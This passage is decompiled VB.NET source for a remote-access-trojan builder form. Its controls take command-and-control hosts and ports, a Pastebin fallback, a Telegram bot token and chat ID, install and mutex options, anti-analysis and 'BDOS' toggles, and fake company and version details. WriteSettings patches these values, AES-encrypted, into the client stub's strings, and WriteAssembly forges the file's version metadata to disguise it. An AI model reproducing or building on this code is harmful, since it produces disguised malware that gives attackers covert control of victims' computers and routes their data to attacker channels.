            Me.groupBox4.Margin = New Padding(2)
            Me.groupBox4.Name = "groupBox4"
            Me.groupBox4.Padding = New Padding(2)
            Me.groupBox4.Size = New Size(390, &H11D)
            Me.groupBox4.TabIndex = 8
            Me.groupBox4.TabStop = False
            Me.groupBox4.Text = "Assembly Information"
            Me.btnClone.BackColor = Color.Transparent
            Me.btnClone.Enabled = False
            Me.btnClone.FlatStyle = FlatStyle.Flat
            Me.btnClone.Location = New Point(&H12E, &H1C)
            Me.btnClone.Margin = New Padding(2)
            Me.btnClone.Name = "btnClone"
            Me.btnClone.Size = New Size(&H45, &H19)
            Me.btnClone.TabIndex = &H15
            Me.btnClone.Text = "Clone"
            Me.btnClone.UseVisualStyleBackColor = False
            AddHandler Me.btnClone.Click, New EventHandler(AddressOf Me.BtnClone_Click)
            Me.btnAssembly.AutoSize = True
            Me.btnAssembly.BackColor = Color.Transparent
            Me.btnAssembly.Location = New Point(10, &H13)
            Me.btnAssembly.Margin = New Padding(2)
            Me.btnAssembly.Name = "btnAssembly"
            Me.btnAssembly.Size = New Size(&H41, &H11)
            Me.btnAssembly.TabIndex = 20
            Me.btnAssembly.Text = "Enable"
            Me.btnAssembly.UseVisualStyleBackColor = False
            AddHandler Me.btnAssembly.CheckedChanged, New EventHandler(AddressOf Me.BtnAssembly_CheckedChanged)
            Me.label14.AutoSize = True
            Me.label14.BackColor = Color.Transparent
            Me.label14.Location = New Point(5, &HE9)
            Me.label14.Margin = New Padding(2, 0, 2, 0)
            Me.label14.Name = "label14"
            Me.label14.Size = New Size(&H65, 13)
            Me.label14.TabIndex = 13
            Me.label14.Text = "Product Version:"
            Me.label13.AutoSize = True
            Me.label13.BackColor = Color.Transparent
            Me.label13.Location = New Point(5, &H105)
            Me.label13.Margin = New Padding(2, 0, 2, 0)
            Me.label13.Name = "label13"
            Me.label13.Size = New Size(&H4D, 13)
            Me.label13.TabIndex = 12
            Me.label13.Text = "File Version:"
            Me.label12.AutoSize = True
            Me.label12.BackColor = Color.Transparent
            Me.label12.Location = New Point(5, &HCE)
            Me.label12.Margin = New Padding(2, 0, 2, 0)
            Me.label12.Name = "label12"
            Me.label12.Size = New Size(&H36, 13)
            Me.label12.TabIndex = 11
            Me.label12.Text = "Original:"
            Me.label11.AutoSize = True
            Me.label11.BackColor = Color.Transparent
            Me.label11.Location = New Point(5, &HB3)
            Me.label11.Margin = New Padding(2, 0, 2, 0)
            Me.label11.Name = "label11"
            Me.label11.Size = New Size(&H4D, 13)
            Me.label11.TabIndex = 10
            Me.label11.Text = "Trademarks:"
            Me.label10.AutoSize = True
            Me.label10.BackColor = Color.Transparent
            Me.label10.Location = New Point(5, &H97)
            Me.label10.Margin = New Padding(2, 0, 2, 0)
            Me.label10.Name = "label10"
            Me.label10.Size = New Size(&H40, 13)
            Me.label10.TabIndex = 9
            Me.label10.Text = "Copyright:"
            Me.label9.AutoSize = True
            Me.label9.BackColor = Color.Transparent
            Me.label9.Location = New Point(5, &H7C)
            Me.label9.Margin = New Padding(2, 0, 2, 0)
            Me.label9.Name = "label9"
            Me.label9.Size = New Size(&H3E, 13)
            Me.label9.TabIndex = 8
            Me.label9.Text = "Company:"
            Me.label7.AutoSize = True
            Me.label7.BackColor = Color.Transparent
            Me.label7.Location = New Point(5, &H61)
            Me.label7.Margin = New Padding(2, 0, 2, 0)
            Me.label7.Name = "label7"
            Me.label7.Size = New Size(&H4B, 13)
            Me.label7.TabIndex = 6
            Me.label7.Text = "Description:"
            Me.label8.AutoSize = True
            Me.label8.BackColor = Color.Transparent
            Me.label8.Location = New Point(7, &H4B)
            Me.label8.Margin = New Padding(2, 0, 2, 0)
            Me.label8.Name = "label8"
            Me.label8.Size = New Size(&H37, 13)
            Me.label8.TabIndex = 4
            Me.label8.Text = "Product:"
            Me.tabPage5.Controls.Add(Me.groupBox5)
            Me.tabPage5.Location = New Point(4, &H19)
            Me.tabPage5.Margin = New Padding(2)
            Me.tabPage5.Name = "tabPage5"
            Me.tabPage5.Padding = New Padding(2)
            Me.tabPage5.Size = New Size(&H2B, 40)
            Me.tabPage5.TabIndex = 4
            Me.tabPage5.Text = "Icon"
            Me.tabPage5.UseVisualStyleBackColor = True
            Me.groupBox5.BackgroundImage = DirectCast(manager.GetObject("groupBox5.BackgroundImage"), Image)
            Me.groupBox5.BackgroundImageLayout = ImageLayout.Stretch
            Me.groupBox5.Controls.Add(Me.chkIcon)
            Me.groupBox5.Controls.Add(Me.label15)
            Me.groupBox5.Controls.Add(Me.txtIcon)
            Me.groupBox5.Controls.Add(Me.btnIcon)
            Me.groupBox5.Controls.Add(Me.picIcon)
            Me.groupBox5.ForeColor = Color.Black
            Me.groupBox5.Location = New Point(4, 11)
            Me.groupBox5.Margin = New Padding(2)
            Me.groupBox5.Name = "groupBox5"
            Me.groupBox5.Padding = New Padding(2)
            Me.groupBox5.Size = New Size(390, &H11D)
            Me.groupBox5.TabIndex = 0
            Me.groupBox5.TabStop = False
            Me.groupBox5.Text = "Add Icon"
            Me.chkIcon.AutoSize = True
            Me.chkIcon.BackColor = Color.Transparent
            Me.chkIcon.Location = New Point(10, &H13)
            Me.chkIcon.Margin = New Padding(2)
            Me.chkIcon.Name = "chkIcon"
            Me.chkIcon.Size = New Size(&H3B, &H11)
            Me.chkIcon.TabIndex = 8
            Me.chkIcon.Text = "Enable"
            Me.chkIcon.UseVisualStyleBackColor = False
            AddHandler Me.chkIcon.CheckedChanged, New EventHandler(AddressOf Me.ChkIcon_CheckedChanged)
            Me.label15.AutoSize = True
            Me.label15.BackColor = Color.Transparent
            Me.label15.Location = New Point(7, &HE7)
            Me.label15.Margin = New Padding(2, 0, 2, 0)
            Me.label15.Name = "label15"
            Me.label15.Size = New Size(&H1D, 13)
            Me.label15.TabIndex = 7
            Me.label15.Text = "Path"
            Me.txtIcon.Enabled = False
            Me.txtIcon.Location = New Point(10, &H100)
            Me.txtIcon.Margin = New Padding(2)
            Me.txtIcon.Name = "txtIcon"
            Me.txtIcon.Size = New Size(&HD3, 20)
            Me.txtIcon.TabIndex = 6
            Me.btnIcon.BackColor = Color.Transparent
            Me.btnIcon.Enabled = False
            Me.btnIcon.FlatStyle = FlatStyle.Flat
            Me.btnIcon.Location = New Point(&HE1, &HF8)
            Me.btnIcon.Margin = New Padding(2)
            Me.btnIcon.Name = "btnIcon"
            Me.btnIcon.Size = New Size(&H47, &H1C)
            Me.btnIcon.TabIndex = 5
            Me.btnIcon.Text = " Browse"
            Me.btnIcon.UseVisualStyleBackColor = False
            AddHandler Me.btnIcon.Click, New EventHandler(AddressOf Me.BtnIcon_Click)
            Me.picIcon.BackColor = Color.Transparent
            Me.picIcon.BorderStyle = BorderStyle.FixedSingle
            Me.picIcon.ErrorImage = Nothing
            Me.picIcon.InitialImage = Nothing
            Me.picIcon.Location = New Point(300, &HC3)
            Me.picIcon.Margin = New Padding(2)
            Me.picIcon.Name = "picIcon"
            Me.picIcon.Size = New Size(&H56, &H54)
            Me.picIcon.SizeMode = PictureBoxSizeMode.StretchImage
            Me.picIcon.TabIndex = 4
            Me.picIcon.TabStop = False
            Me.tabPage6.BackgroundImage = DirectCast(manager.GetObject("tabPage6.BackgroundImage"), Image)
            Me.tabPage6.BackgroundImageLayout = ImageLayout.Stretch
            Me.tabPage6.Controls.Add(Me.groupBox6)
            Me.tabPage6.Location = New Point(4, &H19)
            Me.tabPage6.Margin = New Padding(2)
            Me.tabPage6.Name = "tabPage6"
            Me.tabPage6.Padding = New Padding(2)
            Me.tabPage6.Size = New Size(&H2B, 40)
            Me.tabPage6.TabIndex = 5
            Me.tabPage6.Text = "Build"
            Me.tabPage6.UseVisualStyleBackColor = True
            Me.groupBox6.BackColor = Color.Transparent
            Me.groupBox6.Font = New Font("Microsoft Sans Serif", 9.75!, FontStyle.Regular, GraphicsUnit.Point, 0)
            Me.groupBox6.ForeColor = Color.Black
            Me.groupBox6.Location = New Point(6, &H99)
            Me.groupBox6.Name = "groupBox6"
            Me.groupBox6.Size = New Size(&H179, &H59)
            Me.groupBox6.TabIndex = 3
            Me.groupBox6.TabStop = False
            Me.tbchatid.BackColor = SystemColors.InactiveCaptionText
            Me.tbchatid.BorderStyle = BorderStyle.FixedSingle
            Me.tbchatid.ForeColor = Color.Red
            Me.tbchatid.Location = New Point(11, &HA4)
            Me.tbchatid.Name = "tbchatid"
            Me.tbchatid.Size = New Size(&HE1, 20)
            Me.tbchatid.TabIndex = 1
            Me.tbchatid.Text = "Chat ID"
            Me.tbchatid.TextAlign = HorizontalAlignment.Center
            AddHandler Me.tbchatid.Click, New EventHandler(AddressOf Me.tbchatid_Click)
            AddHandler Me.tbchatid.TextChanged, New EventHandler(AddressOf Me.tbchatid_TextChanged)
            Me.btnBuild.BackColor = Color.Transparent
            Me.btnBuild.BackgroundImageLayout = ImageLayout.Stretch
            Me.btnBuild.FlatStyle = FlatStyle.Flat
            Me.btnBuild.ForeColor = Color.Red
            Me.btnBuild.Location = New Point(11, &HBD)
            Me.btnBuild.Margin = New Padding(2)
            Me.btnBuild.Name = "btnBuild"
            Me.btnBuild.Size = New Size(&HE1, 30)
            Me.btnBuild.TabIndex = 1
            Me.btnBuild.Text = "Build"
            Me.btnBuild.UseVisualStyleBackColor = False
            AddHandler Me.btnBuild.Click, New EventHandler(AddressOf Me.BtnBuild_Click)
            Me.tbtoken.BackColor = SystemColors.InactiveCaptionText
            Me.tbtoken.BorderStyle = BorderStyle.FixedSingle
            Me.tbtoken.ForeColor = Color.Red
            Me.tbtoken.Location = New Point(11, &H8A)
            Me.tbtoken.Name = "tbtoken"
            Me.tbtoken.Size = New Size(&HE1, 20)
            Me.tbtoken.TabIndex = 0
            Me.tbtoken.Text = "Bot API Token"
            Me.tbtoken.TextAlign = HorizontalAlignment.Center
            AddHandler Me.tbtoken.Click, New EventHandler(AddressOf Me.tbtoken_Click)
            AddHandler Me.tbtoken.TextChanged, New EventHandler(AddressOf Me.tbtoken_TextChanged)
            Me.chkObfu.AutoSize = True
            Me.chkObfu.BackColor = Color.Transparent
            Me.chkObfu.ForeColor = Color.Red
            Me.chkObfu.Location = New Point(11, &H74)
            Me.chkObfu.Margin = New Padding(2)
            Me.chkObfu.Name = "chkObfu"
            Me.chkObfu.Size = New Size(&H4F, &H11)
            Me.chkObfu.TabIndex = 2
            Me.chkObfu.Text = "Secure Bot"
            Me.chkObfu.UseVisualStyleBackColor = False
            AddHandler Me.chkObfu.CheckedChanged, New EventHandler(AddressOf Me.chkObfu_CheckedChanged)
            Me.txtPastebin.DataBindings.Add(New Binding("Text", Settings.Default, "Pastebin", True, DataSourceUpdateMode.OnPropertyChanged))
            Me.txtPastebin.Enabled = False
            Me.txtPastebin.Location = New Point(&H47, &HE5)
            Me.txtPastebin.Margin = New Padding(2)
            Me.txtPastebin.Name = "txtPastebin"
            Me.txtPastebin.Size = New Size(&HB6, 20)
            Me.txtPastebin.TabIndex = 8
            Me.txtPastebin.Text = Settings.Default.Pastebin
            Me.toolTip1.SetToolTip(Me.txtPastebin, "IP:PORT .. Example 127.0.0.1:6606")
            Me.txtGroup.DataBindings.Add(New Binding("Text", Settings.Default, "Group", True, DataSourceUpdateMode.OnPropertyChanged))
            Me.txtGroup.Location = New Point(&H20E, &H43)
            Me.txtGroup.Margin = New Padding(2)
            Me.txtGroup.Name = "txtGroup"
            Me.txtGroup.Size = New Size(&HCA, 20)
            Me.txtGroup.TabIndex = &H11
            Me.txtGroup.Text = Settings.Default.Group
            Me.txtMutex.DataBindings.Add(New Binding("Text", Settings.Default, "Mutex", True, DataSourceUpdateMode.OnPropertyChanged))
            Me.txtMutex.Location = New Point(&H20E, &H7C)
            Me.txtMutex.Margin = New Padding(2)
            Me.txtMutex.Name = "txtMutex"
            Me.txtMutex.Size = New Size(&HCA, 20)
            Me.txtMutex.TabIndex = 11
            Me.txtMutex.Text = Settings.Default.Mutex
            Me.textFilename.DataBindings.Add(New Binding("Text", Settings.Default, "Filename", True, DataSourceUpdateMode.OnPropertyChanged))
            Me.textFilename.Enabled = False
            Me.textFilename.Location = New Point(&H45, &HB5)
            Me.textFilename.Margin = New Padding(2)
            Me.textFilename.Name = "textFilename"
            Me.textFilename.Size = New Size(&HB6, 20)
            Me.textFilename.TabIndex = 5
            Me.textFilename.Text = Settings.Default.Filename
            Me.txtFileVersion.BackColor = SystemColors.HighlightText
            Me.txtFileVersion.DataBindings.Add(New Binding("Text", Settings.Default, "txtFileVersion", True, DataSourceUpdateMode.OnPropertyChanged))
            Me.txtFileVersion.Enabled = False
            Me.txtFileVersion.ForeColor = Color.Red
            Me.txtFileVersion.Location = New Point(&H6A, &H103)
            Me.txtFileVersion.Margin = New Padding(2)
            Me.txtFileVersion.Name = "txtFileVersion"
            Me.txtFileVersion.Size = New Size(&H10A, 20)
            Me.txtFileVersion.TabIndex = &H13
            Me.txtFileVersion.Text = Settings.Default.txtFileVersion
            Me.txtProductVersion.BackColor = SystemColors.HighlightText
            Me.txtProductVersion.DataBindings.Add(New Binding("Text", Settings.Default, "txtProductVersion", True, DataSourceUpdateMode.OnPropertyChanged))
            Me.txtProductVersion.Enabled = False
            Me.txtProductVersion.ForeColor = Color.Red
            Me.txtProductVersion.Location = New Point(&H6A, &HE7)
            Me.txtProductVersion.Margin = New Padding(2)
            Me.txtProductVersion.Name = "txtProductVersion"
            Me.txtProductVersion.Size = New Size(&H10A, 20)
            Me.txtProductVersion.TabIndex = &H12
            Me.txtProductVersion.Text = Settings.Default.txtProductVersion
            Me.txtOriginalFilename.BackColor = SystemColors.HighlightText
            Me.txtOriginalFilename.DataBindings.Add(New Binding("Text", Settings.Default, "txtOriginalFilename", True, DataSourceUpdateMode.OnPropertyChanged))
            Me.txtOriginalFilename.Enabled = False
            Me.txtOriginalFilename.ForeColor = Color.Red
            Me.txtOriginalFilename.Location = New Point(&H6A, &HCC)
            Me.txtOriginalFilename.Margin = New Padding(2)
            Me.txtOriginalFilename.Name = "txtOriginalFilename"
            Me.txtOriginalFilename.Size = New Size(&H10A, 20)
            Me.txtOriginalFilename.TabIndex = &H11
            Me.txtOriginalFilename.Text = Settings.Default.txtOriginalFilename
            Me.txtTrademarks.BackColor = SystemColors.HighlightText
            Me.txtTrademarks.DataBindings.Add(New Binding("Text", Settings.Default, "txtTrademarks", True, DataSourceUpdateMode.OnPropertyChanged))
            Me.txtTrademarks.Enabled = False
            Me.txtTrademarks.ForeColor = Color.Red
            Me.txtTrademarks.Location = New Point(&H6A, &HB1)
            Me.txtTrademarks.Margin = New Padding(2)
            Me.txtTrademarks.Name = "txtTrademarks"
            Me.txtTrademarks.Size = New Size(&H10A, 20)
            Me.txtTrademarks.TabIndex = &H10
            Me.txtTrademarks.Text = Settings.Default.txtTrademarks
            Me.txtCopyright.BackColor = SystemColors.HighlightText
            Me.txtCopyright.DataBindings.Add(New Binding("Text", Settings.Default, "txtCopyright", True, DataSourceUpdateMode.OnPropertyChanged))
            Me.txtCopyright.Enabled = False
            Me.txtCopyright.ForeColor = Color.Red
            Me.txtCopyright.Location = New Point(&H6A, &H95)
            Me.txtCopyright.Margin = New Padding(2)
            Me.txtCopyright.Name = "txtCopyright"
            Me.txtCopyright.Size = New Size(&H10A, 20)
            Me.txtCopyright.TabIndex = 15
            Me.txtCopyright.Text = Settings.Default.txtCopyright
            Me.txtCompany.BackColor = SystemColors.HighlightText
            Me.txtCompany.DataBindings.Add(New Binding("Text", Settings.Default, "txtCompany", True, DataSourceUpdateMode.OnPropertyChanged))
            Me.txtCompany.Enabled = False
            Me.txtCompany.ForeColor = Color.Red
            Me.txtCompany.Location = New Point(&H6A, &H7A)
            Me.txtCompany.Margin = New Padding(2)
            Me.txtCompany.Name = "txtCompany"
            Me.txtCompany.Size = New Size(&H10A, 20)
            Me.txtCompany.TabIndex = 14
            Me.txtCompany.Text = Settings.Default.txtCompany
            Me.txtDescription.BackColor = SystemColors.HighlightText
            Me.txtDescription.DataBindings.Add(New Binding("Text", Settings.Default, "txtDescription", True, DataSourceUpdateMode.OnPropertyChanged))
            Me.txtDescription.Enabled = False
            Me.txtDescription.ForeColor = Color.Red
            Me.txtDescription.Location = New Point(&H6A, &H5F)
            Me.txtDescription.Margin = New Padding(2)
            Me.txtDescription.Name = "txtDescription"
            Me.txtDescription.Size = New Size(&H10A, 20)
            Me.txtDescription.TabIndex = 7
            Me.txtDescription.Text = Settings.Default.txtDescription
            Me.txtProduct.BackColor = SystemColors.HighlightText
            Me.txtProduct.DataBindings.Add(New Binding("Text", Settings.Default, "ProductName", True, DataSourceUpdateMode.OnPropertyChanged))
            Me.txtProduct.Enabled = False
            Me.txtProduct.ForeColor = Color.Red
            Me.txtProduct.Location = New Point(&H6A, &H44)
            Me.txtProduct.Margin = New Padding(2)
            Me.txtProduct.Name = "txtProduct"
            Me.txtProduct.Size = New Size(&H10A, 20)
            Me.txtProduct.TabIndex = 5
            Me.txtProduct.Text = Settings.Default.ProductName
            Me.label18.AutoSize = True
            Me.label18.BackColor = Color.Transparent
            Me.label18.ForeColor = Color.Red
            Me.label18.Location = New Point(12, &H56)
            Me.label18.Name = "label18"
            Me.label18.Size = New Size(0, 13)
            Me.label18.TabIndex = 11
            Me.label19.AutoSize = True
            Me.label19.Location = New Point(&H164, &HDA)
            Me.label19.Name = "label19"
            Me.label19.Size = New Size(&HA3, 13)
            Me.label19.TabIndex = 12
            Me.label19.Text = "                                                    "
            MyBase.AutoScaleDimensions = New SizeF(6!, 13!)
            MyBase.AutoScaleMode = AutoScaleMode.Font
            Me.BackColor = Color.Black
            Me.BackgroundImage = DirectCast(manager.GetObject("$this.BackgroundImage"), Image)
            Me.BackgroundImageLayout = ImageLayout.Stretch
            MyBase.ClientSize = New Size(&H1BF, &HE4)
            MyBase.Controls.Add(Me.label19)
            MyBase.Controls.Add(Me.label18)
            MyBase.Controls.Add(Me.tbchatid)
            MyBase.Controls.Add(Me.tabControl1)
            MyBase.Controls.Add(Me.tbtoken)
            MyBase.Controls.Add(Me.chkObfu)
            MyBase.Controls.Add(Me.btnBuild)
            Me.DoubleBuffered = True
            MyBase.FormBorderStyle = FormBorderStyle.SizableToolWindow
            MyBase.Icon = DirectCast(manager.GetObject("$this.Icon"), Icon)
            MyBase.Margin = New Padding(2)
            Me.MaximumSize = New Size(&H1D0, &H10B)
            Me.MinimumSize = New Size(&H1CF, &H10B)
            MyBase.Name = "FormBuilder"
            MyBase.StartPosition = FormStartPosition.CenterParent
            Me.Text = "[++ Builder ++]"
            AddHandler MyBase.Load, New EventHandler(AddressOf Me.Builder_Load)
            Me.groupBox1.ResumeLayout(False)
            Me.groupBox1.PerformLayout
            Me.groupBox2.ResumeLayout(False)
            Me.groupBox2.PerformLayout
            Me.numDelay.EndInit
            DirectCast(Me.pictureBox1, ISupportInitialize).EndInit
            Me.tabControl1.ResumeLayout(False)
            Me.tabPage1.ResumeLayout(False)
            DirectCast(Me.pictureBox2, ISupportInitialize).EndInit
            Me.tabPage3.ResumeLayout(False)
            Me.tabPage3.PerformLayout
            Me.tabPage2.ResumeLayout(False)
            Me.tabPage4.ResumeLayout(False)
            Me.groupBox4.ResumeLayout(False)
            Me.groupBox4.PerformLayout
            Me.tabPage5.ResumeLayout(False)
            Me.groupBox5.ResumeLayout(False)
            Me.groupBox5.PerformLayout
            DirectCast(Me.picIcon, ISupportInitialize).EndInit
            Me.tabPage6.ResumeLayout(False)
            MyBase.ResumeLayout(False)
            MyBase.PerformLayout
        End Sub

        Private Sub pictureBox3_Click(ByVal sender As Object, ByVal e As EventArgs)
        End Sub

        Private Sub pictureBox3_Click_1(ByVal sender As Object, ByVal e As EventArgs)
        End Sub

        Private Sub SaveSettings()
            Try 
                Dim values As New List(Of String)
                Dim str As String
                For Each str In Me.listBoxPort.Items
                    values.Add(str)
                Next
                Settings.Default.Ports = String.Join(",", values)
                Dim list2 As New List(Of String)
                Dim str2 As String
                For Each str2 In Me.listBoxIP.Items
                    list2.Add(str2)
                Next
                Settings.Default.IP = String.Join(",", list2)
                Settings.Default.Save
            Catch obj1 As Object
            End Try
        End Sub

        Private Sub tbchatid_Click(ByVal sender As Object, ByVal e As EventArgs)
            Me.tbchatid.Clear
        End Sub

        Private Sub tbchatid_TextChanged(ByVal sender As Object, ByVal e As EventArgs)
        End Sub

        Private Sub tbtoken_Click(ByVal sender As Object, ByVal e As EventArgs)
            Me.tbtoken.Clear
        End Sub

        Private Sub tbtoken_TextChanged(ByVal sender As Object, ByVal e As EventArgs)
        End Sub

        Private Sub WriteAssembly(ByVal filename As String)
            Try 
                Dim resource As New VersionResource
                resource.LoadFrom(filename)
                resource.FileVersion = Me.txtFileVersion.Text
                resource.ProductVersion = Me.txtProductVersion.Text
                resource.Language = 0
                Dim info1 As StringFileInfo = DirectCast(resource.Item("StringFileInfo"), StringFileInfo)
                info1.Item("ProductName") = Me.txtProduct.Text
                info1.Item("FileDescription") = Me.txtDescription.Text
                info1.Item("CompanyName") = Me.txtCompany.Text
                info1.Item("LegalCopyright") = Me.txtCopyright.Text
                info1.Item("LegalTrademarks") = Me.txtTrademarks.Text
                info1.Item("Assembly Version") = resource.ProductVersion
                info1.Item("InternalName") = Me.txtOriginalFilename.Text
                info1.Item("OriginalFilename") = Me.txtOriginalFilename.Text
                info1.Item("ProductVersion") = resource.ProductVersion
                info1.Item("FileVersion") = resource.FileVersion
                resource.SaveTo(filename)
            Catch exception As Exception
                Throw New ArgumentException(("Assembly: " & exception.Message))
            End Try
        End Sub

        Private Sub WriteSettings(ByVal asmDef As ModuleDefMD, ByVal AsmName As String)
            Try 
                Dim buffer As Byte()
                Dim randomString As String = Methods.GetRandomString(&H20)
                Dim aes As New Aes256(randomString)
                Dim certificate1 As New X509Certificate2(Settings.CertificatePath, "", X509KeyStorageFlags.Exportable)
                Dim certificate As New X509Certificate2(certificate1.Export(X509ContentType.Cert))
                Using provider As RSACryptoServiceProvider = DirectCast(certificate1.PrivateKey, RSACryptoServiceProvider)
                    Dim rgbHash As Byte() = Sha256.ComputeHash(Encoding.UTF8.GetBytes(randomString))
                    buffer = provider.SignHash(rgbHash, CryptoConfig.MapNameToOID("SHA256"))
                End Using
                Dim def As TypeDef
                For Each def In asmDef.Types
                    asmDef.Assembly.Name = Path.GetFileNameWithoutExtension(AsmName)
                    asmDef.Name = Path.GetFileName(AsmName)
                    If (def.Name Is "Settings") Then
                        Dim def2 As MethodDef
                        For Each def2 In def.Methods
                            If (Not def2.Body Is Nothing) Then
                                Dim i As Integer
                                For i = 0 To Enumerable.Count(Of Instruction)(def2.Body.Instructions) - 1
                                    If (def2.Body.Instructions.Item(i).OpCode Is OpCodes.Ldstr) Then
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%Ports%") Then
                                            If (Me.chkPastebin.Enabled AndAlso Me.chkPastebin.Checked) Then
                                                def2.Body.Instructions.Item(i).Operand = aes.Encrypt("null")
                                            Else
                                                Dim values As New List(Of String)
                                                Dim str2 As String
                                                For Each str2 In Me.listBoxPort.Items
                                                    values.Add(str2)
                                                Next
                                                def2.Body.Instructions.Item(i).Operand = aes.Encrypt(String.Join(",", values))
                                            End If
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%Hosts%") Then
                                            If (Me.chkPastebin.Enabled AndAlso Me.chkPastebin.Checked) Then
                                                def2.Body.Instructions.Item(i).Operand = aes.Encrypt("null")
                                            Else
                                                Dim list2 As New List(Of String)
                                                Dim str3 As String
                                                For Each str3 In Me.listBoxIP.Items
                                                    list2.Add(str3)
                                                Next
                                                def2.Body.Instructions.Item(i).Operand = aes.Encrypt(String.Join(",", list2))
                                            End If
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%Install%") Then
                                            def2.Body.Instructions.Item(i).Operand = aes.Encrypt(Me.checkBox1.Checked.ToString.ToLower)
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%Folder%") Then
                                            def2.Body.Instructions.Item(i).Operand = Me.comboBoxFolder.Text
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%File%") Then
                                            def2.Body.Instructions.Item(i).Operand = Me.textFilename.Text
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%TelegramToken%") Then
                                            def2.Body.Instructions.Item(i).Operand = aes.Encrypt(Me.tbtoken.Text)
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%TelegramChatID%") Then
                                            def2.Body.Instructions.Item(i).Operand = aes.Encrypt(Me.tbchatid.Text)
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%Version%") Then
                                            def2.Body.Instructions.Item(i).Operand = aes.Encrypt(Settings.Version.Replace("WorldWind", ""))
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%Key%") Then
                                            def2.Body.Instructions.Item(i).Operand = Convert.ToBase64String(Encoding.UTF8.GetBytes(randomString))
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%MTX%") Then
                                            If String.IsNullOrWhiteSpace(Me.txtMutex.Text) Then
                                                def2.Body.Instructions.Item(i).Operand = Me.getRandomCharacters
                                            Else
                                                def2.Body.Instructions.Item(i).Operand = aes.Encrypt(Me.txtMutex.Text)
                                            End If
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%Anti%") Then
                                            def2.Body.Instructions.Item(i).Operand = aes.Encrypt(Me.chkAnti.Checked.ToString.ToLower)
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%Certificate%") Then
                                            def2.Body.Instructions.Item(i).Operand = aes.Encrypt(Convert.ToBase64String(certificate.Export(X509ContentType.Cert)))
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%Serversignature%") Then
                                            def2.Body.Instructions.Item(i).Operand = aes.Encrypt(Convert.ToBase64String(buffer))
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%BDOS%") Then
                                            def2.Body.Instructions.Item(i).Operand = aes.Encrypt(Me.chkBdos.Checked.ToString.ToLower)
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%Pastebin%") Then
                                            If Me.chkPastebin.Checked Then
                                                def2.Body.Instructions.Item(i).Operand = aes.Encrypt(Me.txtPastebin.Text)
                                            Else
                                                def2.Body.Instructions.Item(i).Operand = aes.Encrypt("null")
                                            End If
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%Delay%") Then
                                            def2.Body.Instructions.Item(i).Operand = Me.numDelay.Value.ToString
                                        End If
                                        If (def2.Body.Instructions.Item(i).Operand.ToString = "%Group%") Then
                                            def2.Body.Instructions.Item(i).Operand = aes.Encrypt(Me.txtGroup.Text)
                                        End If
                                    End If
                                Next i
                            End If
                        Next
                    End If
                Next
            Catch exception As Exception
                Throw New ArgumentException(("WriteSettings: " & exception.Message))
            End Try
        End Sub


        ' Fields
        Private Const alphabet As String = "口囗土士夂夊夕大女子宀寸小尢尸屮山巛工己巾干幺广廴廾弋弓彐彡彳二亠人儿入八冂冖冫几凵刀力勹匕匚匸十卜卩厂厶又一丨丶丿乙亅龠龍龜鼻齊黽鼎鼓鼠黃黍黑黹魚鳥鹵鹿麥麻馬骨高髟鬥鬯鬲鬼面革韋韭音頁風飛食首香金長門阜隶隹雨靑非見角言谷豆豕豸貝赤走足身車辛辰辵邑酉釆里竹米糸缶网羊羽老而耒耳聿肉臣自至臼舌舛舟艮色艸虍虫血行衣襾玄玉瓜瓦甘生用田疋疒癶白皮皿目矛矢石示禸禾穴立心戈戶手支攴文斗斤方无日曰月木欠止歹殳毋比毛氏气水火爪父爻爿片牙牛犬口囗土士夂夊夕大女子宀寸小尢尸屮山巛工己巾干幺广廴廾弋弓彐彡彳二亠人儿入八冂冖冫几凵刀力勹匕匚匸十卜卩厂厶又心戈戶手支攴文斗斤方无日曰月木欠止歹殳毋比毛氏气水火爪父爻爿片牙牛犬"
        Private btnAddIP As Button
        Private btnAddPort As Button
        Private btnAssembly As CheckBox
        Private btnBuild As Button
        Private btnClone As Button
        Private btnIcon As Button
        Private btnRemoveIP As Button
        Private btnRemovePort As Button
        Private checkBox1 As CheckBox
        Private chkAnti As CheckBox
        Private chkBdos As CheckBox
        Private chkIcon As CheckBox
        Private chkObfu As CheckBox
        Private chkPastebin As CheckBox
        Private comboBoxFolder As ComboBox
        Private components As IContainer
        Private groupBox1 As GroupBox
        Private groupBox2 As GroupBox
        Private groupBox3 As GroupBox
        Private groupBox4 As GroupBox
        Private groupBox5 As GroupBox
        Private groupBox6 As GroupBox
        Private label1 As Label
        Private label10 As Label
        Private label11 As Label
        Private label12 As Label
        Private label13 As Label
        Private label14 As Label
        Private label15 As Label
        Private label16 As Label
        Private label17 As Label
        Private label18 As Label
        Private label19 As Label
        Private label2 As Label
        Private label3 As Label
        Private label4 As Label
        Private label5 As Label
        Private label6 As Label
        Private label7 As Label
        Private label8 As Label
        Private label9 As Label
        Private listBoxIP As ListBox
        Private listBoxPort As ListBox
        Private numDelay As NumericUpDown
        Private picIcon As PictureBox
        Private pictureBox1 As PictureBox
        Private pictureBox2 As PictureBox
        Private ReadOnly random As Random = New Random
        Private tabControl1 As TabControl
        Private tabPage1 As TabPage
        Private tabPage2 As TabPage
        Private tabPage3 As TabPage
        Private tabPage4 As TabPage
        Private tabPage5 As TabPage
        Private tabPage6 As TabPage
        Private tbchatid As TextBox
        Private tbtoken As TextBox
        Private textFilename As TextBox
        Private textIP As TextBox
        Private textPort As TextBox
        Private toolTip1 As ToolTip
        Private txtCompany As TextBox
        Private txtCopyright As TextBox
        Private txtDescription As TextBox
        Private txtFileVersion As TextBox
        Private txtGroup As TextBox
        Private txtIcon As TextBox
        Private txtMutex As TextBox
